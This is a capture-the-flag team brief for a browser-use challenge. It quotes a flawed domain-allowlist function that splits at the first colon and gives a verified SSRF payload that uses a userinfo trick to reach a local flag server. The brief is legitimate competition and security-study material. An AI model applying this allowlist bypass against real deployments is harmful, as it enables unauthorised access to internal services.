# SHARED BRIEF — browser-use-old (yccyber BSPW 2026)

## Goal
Get the remote task runner to fetch and return `http://127.0.0.1:9999/flag`.
Flag format `flag{...}`. Submit with `ycc.py submit browser-use-old "<flag>"`.

## Root dir
`/Users/joaopanizzutti/Documents/homodeus/ctf/yccyber-bspw-2026/challenges/browser-use-old`
- `kit/browser-use-old/` = exact remote build (server.py, Dockerfile, start.sh)
- `work/` = scratch + evidence, `payloads/` = final inputs

## The vulnerable function (verbatim browser-use 0.1.43, context.py L752-778)
```python
parsed_url = urlparse(url)
domain = parsed_url.netloc.lower()
if url == 'about:blank': return True
if ':' in domain: domain = domain.split(':')[0]     # <-- strips at FIRST colon
return any(domain == a.lower() or domain.endswith('.' + a.lower()) for a in allowed)
```
allowlist = `['example.com']`.
The fetch side uses `http.client.HTTPConnection(parsed.hostname, parsed.port or 80)`
which resolves hostname/port AFTER stripping userinfo. Divergence = SSRF.

## COORDINATOR-VERIFIED CANDIDATE (already reproduced against the copied function)
```
http://example.com:pass@127.0.0.1:9999/flag
```
- netloc = `example.com:pass@127.0.0.1:9999` -> split(':')[0] = `example.com` -> ALLOWED
- parsed.hostname = `127.0.0.1`, parsed.port = `9999` -> fetches the flag server
- Negative control `http://127.0.0.1:9999/flag` -> 403 (netloc `127.0.0.1:9999` -> `127.0.0.1`, rejected)

## Deliverable format
Write `work/<your-lane>.md` with: command(s) run, raw output, PASS/FAIL per claim.
Do not edit files outside `work/` except `payloads/` (lane W2 only) and `RESULT.md` (lane W3 only).
Never touch `kit/`. Use `--platform linux/amd64` for every docker command.
